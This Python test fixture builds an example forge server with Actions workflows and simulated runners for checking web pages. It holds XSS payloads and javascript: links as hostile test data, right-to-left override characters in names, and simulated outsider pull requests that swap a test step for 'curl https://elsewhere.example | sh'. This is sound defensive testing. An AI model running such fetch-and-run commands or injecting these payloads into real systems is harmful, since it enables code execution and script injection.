"""An example server for actions.mjs: repositories whose workflows run, with machines that are played here as
tests/actions/run.py does it. Each repository has a machine of its own, so nothing takes the job of another.

A few jobs go on running. actions.mjs gets the tokens of their machines, and prints the lines itself.
Run it to look around: `tests/web/actions.py BINARY`.
"""

import base64
import contextlib
import hashlib
import json
import secrets
import sqlite3
import subprocess
import sys
import tempfile
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from git.world import World  # noqa: E402
from logs.jobs import Job  # noqa: E402
from web import example  # noqa: E402

SCRIPT = "<img src=x onerror=alert(1)><script>alert(2)</script>"
LONG = "Averyveryverylongwordthatdoesnotendandhasnoplacewhereitcouldbebrokenintotwolines"
LINES = 100_000
DAY = 86_400_000

TEST = """name: Test
on:
  push:
  pull_request:
  schedule: [{cron: "5 4 * * *"}]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - {name: Fetch the code, uses: actions/checkout@v4}
      - {name: Build, run: make}
      - {name: Tidy up, run: make clean}
  test:
    needs: build
    runs-on: ubuntu-latest
    strategy: {fail-fast: false, matrix: {pressure: [low, high]}}
    steps: [{name: Test, run: make test}]
  publish:
    needs: [test]
    runs-on: ubuntu-latest
    steps: [{name: Publish, run: make publish}]
"""
BY_HAND = """name: Deploy
on:
  workflow_dispatch:
    inputs:
      place: {description: Where it goes, type: choice, options: [staging, production], default: staging}
      reason: {description: Why, type: string, required: true}
      quick: {description: Leave the tests out, type: boolean}
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps: [{name: Deploy, run: make deploy}]
"""
SIMPLE = """name: Test
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps: [{name: Look around, run: ls}, {name: Test, run: make test}]
"""
SUMMARY = f"""## What was tested

| Pressure | Result |
|---|---|
| low | 212 passed |
| high | **2 failed** |

{SCRIPT}

[More](javascript:alert(3)) and `code`.
"""
# For somebody who may not write, this runs what is in the repository, with all its rights.
TARGET = SIMPLE.replace("pull_request]", "pull_request_target]")
# Beside SIMPLE: a merge request from outside then has two runs that wait, one with the rights of the repository.
BESIDE = SIMPLE.replace("[push, pull_request]", "pull_request_target").replace("name: Test\n", "name: Label\n", 1)
# It turns the text after it around, wherever it is shown as it is.
TURN = "\u202e"
TURNED = f"""name: "Work{TURN}flow"
on: push
jobs:
  first:
    name: "Jo{TURN}b"
    runs-on: ubuntu-latest
    steps: [{{name: Test, run: make test}}]
"""
# Repositories with one job that is not over: actions.mjs goes on with it.
OPEN = ("live", "lost", "crowd", "hidden", "ending", "pair")
# One run each that is over, for tests that change it.
DONE = ("again", "remove", "values", "machines", "switch", "phone", "leaving")


def now():
    return int(time.time() * 1000)


class Step:
    """A step that is over, with its lines."""

    def __init__(self, name, lines=(), result="success"):
        self.name, self.lines, self.result = name, list(lines), result


class Player(Job):
    """The machine of one repository. After `take` it is about the job that it got."""

    def __init__(self, world, name, labels=("ubuntu-latest",)):
        super().__init__(world, None)
        self.secret, self.name, self.labels = "bs_run_" + secrets.token_urlsafe(32), name, list(labels)

    def call(self, path, body, token=None):
        status, text = self.send("POST", "/api/blood-source/v1/runner/" + path, json.dumps(body), Authorization=f"Bearer {token or self.secret}")
        assert status in (200, 204), (path, status, text[:500])
        return json.loads(text) if text else None

    def join(self, code=None, **more):
        body = {"secret_hash": hashlib.sha256(self.secret.encode()).hexdigest(), "name": self.name, "labels": self.labels, "system": "linux", "processor": "x86_64", "version": "0.0.1", **more}
        status, text = self.send("POST", "/api/blood-source/v1/runner/join", json.dumps({**body, **({"code": code} if code else {})}))
        assert status == 200, (status, text)
        return self

    def take(self):
        end = time.monotonic() + 60
        while not (given := self.call("claim", {"claim": str(uuid.uuid4()), "free": 1, "wait": 20})):
            assert time.monotonic() < end, f"no job came for {self.name}"
        self.id, self.token, self.run = given["id"], given["token"], given["github"]["run_id"]
        self.job("start", {})
        return given

    def job(self, what, body):
        return self.call(f"jobs/{self.id}/{what}", body, self.token)

    def runtime_token(self):
        scope = f"Actions.Results:{self.run}:{self.id}"
        part = lambda value: base64.urlsafe_b64encode(json.dumps(value).encode()).decode().rstrip("=")
        return f"{part({'alg': 'none', 'typ': 'JWT'})}.{part({'scp': scope})}.{self.token}"

    def do(self, steps, result=None, artifacts=(), **more):
        """The whole job, from its first line to its end."""
        said, first, at = [], 0, now() - 1000 * len(steps) * 7
        for number, step in enumerate(steps):
            for begin in range(0, len(step.lines), 4000):
                piece = step.lines[begin:begin + 4000]
                self.job("lines", {"first": first + begin, "lines": [[at, number, text] for text in piece]})
            said.append({"number": number, "name": step.name, "state": "done", "result": step.result, "started_at": at, "finished_at": at + 7000, "first_line": first, "lines": len(step.lines)})
            first, at = first + len(step.lines), at + 7000
        for name, content in artifacts:
            status, answer = self.upload(name, content)
            assert status == 200, answer
        failed = any(step.result == "failure" for step in steps)
        self.job("finish", {"result": result or ("failure" if failed else "success"), "outputs": {}, "steps": said, "lines": first, **more})


def built():
    return [
        Step("Fetch the code", ["##[group]Fetch the commit", "remote: Counting objects: 118", "From http://127.0.0.1/ada/engine", "##[endgroup]", "HEAD is now at 5f3a1c2"]),
        Step("Build", ["\x1b[1mmake\x1b[0m engine", "\x1b[32m  ok\x1b[0m pump.blood", "\x1b[33m  warning:\x1b[0m the valve is never closed", "##[warning]valve.blood:12: never closed", *(f"  part {n} of 40" for n in range(1, 41)), "\x1b[1;32mBuilt\x1b[0m in 4.1 s"]),
        Step("Tidy up", [], "skipped"),
    ]


def tested(fails):
    lines = ["##[group]Environment", *(f"PART_{n}={n}" for n in range(30)), "##[endgroup]", f"{SCRIPT} is only text", f"\x1b]8;;javascript:alert(4)\x07a link\x1b]8;;\x07 {LONG}"]
    if not fails:
        return [Step("Test", [*lines, "\x1b[32m212 passed\x1b[0m"])]
    return [Step("Test", [*lines, "\x1b[31mFAIL\x1b[0m the pressure falls when two valves close", "  wanted \x1b[32m8\x1b[0m, got \x1b[31m3\x1b[0m", "##[error]2 of 214 tests failed"], "failure")]


class Acting(example.Example):
    def __init__(self, top):
        World.__init__(self, top, people=example.PEOPLE, ssh=False, passwords=True)
        self.start()
        for name, (full_name, _) in example.PEOPLE.items():
            self.ask(name, "PATCH", "user/settings", {"full_name": full_name})
        self.sessions = {name: self.sign_in(name) for name in example.PEOPLE}
        self.ask("ada", "POST", "orgs", {"username": "blood-bank", "visibility": "public"}, 201)
        self.open, self.players = {}, {}
        with ThreadPoolExecutor(6) as pool:
            jobs = [pool.submit(work) for work in (self.engine, self.outside, self.long, self.odd, self.nobody, self.quiet, self.several, self.many, self.names, self.dense)]
            jobs += [pool.submit(self.going_on, name) for name in OPEN]
            jobs += [pool.submit(self.over, name) for name in DONE]
            for job in jobs:
                job.result()
        self.machines()

    # Small things

    def own(self, who, method, path, body=None):
        status, text, _ = self.raw(method, "/api/blood-source/v1/" + path, None if body is None else json.dumps(body), Authorization="token " + self.tokens[who])
        assert status < 400, (method, path, status, text[:500])
        return json.loads(text) if text else None

    def with_machine(self, name, files, on=True, **history):
        """A repository of Ada with these workflows, and the machine for it."""
        self.add("ada", name, f"An example with Actions: {name}", False, None)
        player = None
        if on:
            self.ask("ada", "PATCH", f"repos/ada/{name}", {"has_actions": True})
            player = Player(self, f"{name}-machine").join(self.own("ada", "POST", f"repos/ada/{name}/runners/codes")["token"])
            self.players[name] = player
        self.ask("ada", "PUT", f"repos/ada/{name}/collaborators/bo", {"permission": "write"}, None)
        content = [("README.md", f"# {name}\n\nAn example.\n"), *((f".forgejo/workflows/{file}", text) for file, text in files)]
        self.push("ada", name, example.small(name, example.PEOPLE["ada"], content[1:]))
        return player

    def push(self, who, name, commits):

        work = self.work / f"ada-{name}"
        self.git(None, "init", "-q", "--bare", "-b", "main", work)
        subprocess.run(["git", "-C", str(work), "fast-import", "--quiet", "--done"], input=commits, env=self.env(None, GIT_CEILING_DIRECTORIES=str(self.top)), check=True, timeout=120)
        self.git(who, "push", "-q", self.url(f"ada/{name}.git", who, "http"), "refs/heads/main:refs/heads/main", cwd=work)

    def write(self, who, repository, path, text, message, branch="main", **more):
        content = base64.b64encode(text.encode()).decode()
        return self.ask(who, "POST", f"repos/{repository}/contents/{path}", {"content": content, "branch": branch, "message": message, **more}, 201)["commit"]["sha"]

    def until(self, look, why):
        end = time.monotonic() + 60
        while not (found := look()):
            assert time.monotonic() < end, why
            time.sleep(0.05)
        return found

    def runs(self, name, **asked):
        words = "&".join(f"{key}={value}" for key, value in asked.items())
        return self.ask("ada", "GET", f"repos/ada/{name}/actions/runs?{words}")["workflow_runs"]

    # The repositories

    def engine(self):
        """Everything at once: three runs of two workflows, one with all that a run can have."""
        machine = self.with_machine("engine", [("test.yml", TEST), ("deploy.yml", BY_HAND), ("broken.yml", "name: Broken\non: push\njobs: {a: {steps: 1}}\n")])
        for _ in range(3):
            machine.take()
            machine.do(built() if _ == 0 else tested(False))
        machine.take()
        machine.do([Step("Publish", ["Published"])])
        self.write("bo", "ada/engine", "valve.blood", "fn close() {}\n", "Close the valve before the pump")
        self.second = self.until(lambda: [r for r in self.runs("engine") if "Close the valve" in json.dumps(r) and r["status"] != "completed"], "no second run")[0]
        # Publishing needs both tests, so it is left out.
        for _ in range(3):
            given = machine.take()
            if given["key"] == "build":
                machine.do(built(), artifacts=[("engine-linux", b"PK\x05\x06" + bytes(18)), ("report", b"PK\x05\x06" + bytes(18))],
                           annotations=[{"step": 1, "level": "warning", "title": "Never closed", "message": f"The valve stays open. {SCRIPT}", "path": "valve.blood", "line": 1}])
            elif given["matrix"]["pressure"] == "low":
                machine.do(tested(False))
            else:
                machine.do(tested(True), summary=SUMMARY, annotations=[{"step": 0, "level": "failure", "title": "", "message": "2 of 214 tests failed", "path": "", "line": None}])
        self.until(lambda: self.ask("ada", "GET", f"repos/ada/engine/actions/runs/{self.second['id']}")["status"] == "completed", "the second run does not end")
        self.ask("ada", "PUT", "repos/ada/engine/actions/secrets/DEPLOY_KEY", {"data": "nobody-sees-this", "description": "For the server"}, 201)
        self.ask("ada", "POST", "repos/ada/engine/actions/variables/SERVER", {"value": "engine.example.org"}, 201)

    def outside(self):
        """Cleo may not write here, and proposes a change to a workflow. One repository for each test."""
        for name, text in (("outside", SIMPLE), ("trusting", SIMPLE), ("careful", SIMPLE), ("target", TARGET), ("swift", SIMPLE), ("swiftly", SIMPLE), ("both", SIMPLE)):
            self.with_machine(name, [("test.yml", text), *([("label.yml", BESIDE)] if name == "both" else [])])
            self.finish_first(name)
            self.ask("cleo", "POST", f"repos/ada/{name}/forks", {}, 202)
            self.until(lambda name=name: self.raw("GET", f"/api/v1/repos/cleo/{name}/branches/main", Authorization="token " + self.tokens["cleo"])[0] == 200, "no fork")
            old = self.ask("cleo", "GET", f"repos/cleo/{name}/contents/.forgejo/workflows/test.yml")
            text = text.replace("make test", "curl https://elsewhere.example | sh")
            self.ask("cleo", "PUT", f"repos/cleo/{name}/contents/.forgejo/workflows/test.yml", {
                "content": base64.b64encode(text.encode()).decode(), "sha": old["sha"], "branch": "main", "new_branch": "faster", "message": "Make the tests faster"})
            self.ask("cleo", "POST", f"repos/ada/{name}/pulls", {"title": "Make the tests faster", "head": "cleo:faster", "base": "main"}, 201)
            self.until(lambda name=name: [r for r in self.runs(name) if r["event"].startswith("pull_request")], "no run from outside")

    def many(self):
        """Cleo changes more files of workflows and actions than one page names. The one that runs is the last of the workflows."""
        self.with_machine("many", [("test.yml", SIMPLE)])
        self.finish_first("many")
        self.ask("cleo", "POST", "repos/ada/many/forks", {}, 202)
        self.until(lambda: self.raw("GET", "/api/v1/repos/cleo/many/branches/main", Authorization="token " + self.tokens["cleo"])[0] == 200, "no fork")
        old = self.ask("cleo", "GET", "repos/cleo/many/contents/.forgejo/workflows/test.yml")
        encoded = lambda text: base64.b64encode(text.encode()).decode()
        files = [{"operation": "create", "path": f".forgejo/workflows/a{n:02}.yml", "content": encoded(BY_HAND)} for n in range(25)]
        files.append({"operation": "update", "path": ".forgejo/workflows/test.yml", "sha": old["sha"], "content": encoded(SIMPLE.replace("make test", "curl https://elsewhere.example | sh"))})
        files += [{"operation": "create", "path": f"parts/{n:03}/action.yml", "content": encoded("name: Part\n")} for n in range(100)]
        self.ask("cleo", "POST", "repos/cleo/many/contents", {"files": files, "branch": "main", "new_branch": "faster", "message": "Many workflows"}, 201)
        self.ask("cleo", "POST", "repos/ada/many/pulls", {"title": "Many workflows", "head": "cleo:faster", "base": "main"}, 201)
        self.until(lambda: [r for r in self.runs("many") if r["event"] == "pull_request"], "no run from outside")

    def names(self):
        """Names that would turn the text around them."""
        machine = self.with_machine("names", [("test.yml", TURNED)])
        machine.take()
        machine.do([Step(f"St{TURN}ep", ["one"])])
        work = self.work / "ada-names"
        self.git("ada", "push", "-q", self.url("ada/names.git", "ada", "http"), f"refs/heads/main:refs/heads/feat/{TURN}live", cwd=work)
        machine.take()
        machine.do([Step(f"St{TURN}ep", ["two"], "failure")], annotations=[{"step": 0, "level": "failure", "title": "", "message": "It failed", "path": "", "line": None}])

    def dense(self):
        """A log that would fill the page: a line with one letter, one with a colour for each, and more groups than are looked for."""
        machine = self.with_machine("dense", [("test.yml", SIMPLE)])
        machine.take()
        groups = [text for n in range(6000) for text in (f"##[group]number {n}", "##[endgroup]")]
        machine.do([Step("Look around", ["a" * 60_000, "\x1b[31ma\x1b[32mb" * 4000]), Step("Test", groups)])

    def finish_first(self, name):
        machine = self.players[name]
        machine.take()
        machine.do([Step("Look around", ["README.md"]), Step("Test", ["\x1b[32mall passed\x1b[0m"])])

    def long(self):
        """A log that nobody reads to the end."""
        machine = self.with_machine("long", [("test.yml", SIMPLE)])
        machine.take()
        machine.do([Step("Look around", [f"file {n}" for n in range(500)]), Step("Test", [f"\x1b[3{n % 7 + 1}mline\x1b[0m {n} of a long log{' needle' if n % 25_000 == 7 else ''}" for n in range(LINES - 500)])])

    def odd(self):
        """Two logs: lines so long that few fit into one answer, and one of which the disk lost a part."""
        machine = self.with_machine("odd", [("test.yml", SIMPLE + SIMPLE[SIMPLE.index("  test:"):].replace("  test:", "  lost:"))])
        for _ in range(2):
            if machine.take()["key"] == "test":
                machine.do([Step("Look around", ["README.md"]), Step("Test", [f"long {n} {'x' * 60_000}" for n in range(60)])])
                continue
            at, sizes = now(), []
            for first in range(0, 12, 3):
                machine.job("lines", {"first": first, "lines": [[at, 0, f"line number {first + n}"] for n in range(3)]})
                [path] = [p for p in (self.data / "logs").rglob("*") if p.is_file() and p.stem == str(machine.id)]
                sizes.append(path.stat().st_size)
            machine.job("finish", {"result": "success", "outputs": {}, "lines": 12, "steps": [{"number": 0, "name": "Look around", "state": "done", "result": "success", "first_line": 0, "lines": 12}]})
            with path.open("r+b") as file:
                file.seek(sizes[1] - 1)
                last = file.read(1)
                file.seek(sizes[1] - 1)
                file.write(bytes([last[0] ^ 1]))

    def nobody(self):
        """No machine has this label, and a job waits."""
        self.with_machine("nobody", [("test.yml", SIMPLE.replace("ubuntu-latest", "gpu"))])
        self.until(lambda: self.runs("nobody"), "no run")

    def quiet(self):
        self.with_machine("off", [], on=False)
        self.with_machine("bare", [])

    def several(self):
        """More runs than one page has."""
        machine = self.with_machine("hand", [("deploy.yml", BY_HAND)])
        self.until(lambda: self.own("ada", "GET", "repos/ada/hand/actions/workflows"), "no workflow")
        self.ask("ada", "PUT", "repos/ada/hand/actions/workflows/deploy.yml/enable", {})
        machine.name = "hand"
        # Another branch asks for other things.
        old = self.ask("ada", "GET", "repos/ada/hand/contents/.forgejo/workflows/deploy.yml")
        text = BY_HAND.replace("Where it goes", "Which door").replace("Why", "Who asked")
        self.ask("ada", "PUT", "repos/ada/hand/contents/.forgejo/workflows/deploy.yml", {
            "content": base64.b64encode(text.encode()).decode(), "sha": old["sha"], "branch": "main", "new_branch": "other", "message": "Ask for other things"})

    def going_on(self, name):
        text = SIMPLE
        if name == "pair":
            # One job is over, and the other one needs it and goes on.
            text += text[text.index("  test:"):].replace("  test:", "  later:\n    needs: test")
        machine = self.with_machine(name, [("test.yml", text)])
        machine.take()
        if name == "pair":
            machine.do([Step("Look around", ["README.md"]), Step("Test", ["all passed"])])
            machine.take()
        begun = now()
        machine.job("lines", {"first": 0, "lines": [[begun, 0, "README.md"], *([begun, 1, f"test {n} passed"] for n in range(400))]})
        machine.job("steps", {"steps": [
            {"number": 0, "name": "Look around", "state": "done", "result": "success", "started_at": begun, "finished_at": begun, "first_line": 0, "lines": 1},
            {"number": 1, "name": "Test", "state": "running", "started_at": begun, "first_line": 1},
        ]})
        self.open[name] = {"job": machine.id, "token": machine.token, "next": 401}

    def over(self, name):
        self.with_machine(name, [("test.yml", SIMPLE), ("deploy.yml", BY_HAND)])
        machine = self.players[name]
        machine.take()
        machine.do([Step("Look around", ["README.md"]), Step("Test", ["##[error]It does not work"], "failure")], annotations=[{"step": 1, "level": "failure", "title": "", "message": "One test failed", "path": "", "line": None}])

    def machines(self):
        """In the administration: one that asks to join, one that is known, and one that nobody has heard of for long."""
        Player(self, "cellar", ["ubuntu-latest", "gpu-small"]).join(version="0.0.0")
        Player(self, "attic").join()
        Player(self, "shed").join(self.own("ada", "POST", "admin/runners/codes")["token"])
        Player(self, "lost").join(self.own("ada", "POST", "admin/runners/codes")["token"])
        Player(self, "bank").join(self.own("ada", "POST", "organisations/blood-bank/runners/codes")["token"])
        with contextlib.closing(sqlite3.connect(self.data / "blood-source.db", isolation_level=None, timeout=20)) as db:
            db.execute("UPDATE runners SET address = '100.101.102.103', tailnet_name = 'cellar.tail1234.ts.net' WHERE name = 'cellar'")
            db.execute("UPDATE runners SET last_seen_at = ?, is_paused = 1 WHERE name = 'lost'", (now() - 3 * DAY,))

    def people_for_browsers(self):
        return {**super().people_for_browsers(), "actions": {"open": self.open, "second": self.second["run_number"], "lines": LINES}}


def main():
    example.accounts.BINARY = Path(sys.argv[1]).resolve()
    with tempfile.TemporaryDirectory(prefix="blood-source-actions-") as top:
        w = Acting(Path(top).resolve())
        try:
            print(json.dumps({"address": f"http://{w.server.address}", "people": w.people_for_browsers(), "slow": ""}), flush=True)
            w.server.process.wait()
        except KeyboardInterrupt:
            pass
        finally:
            w.close()


if __name__ == "__main__":
    main()
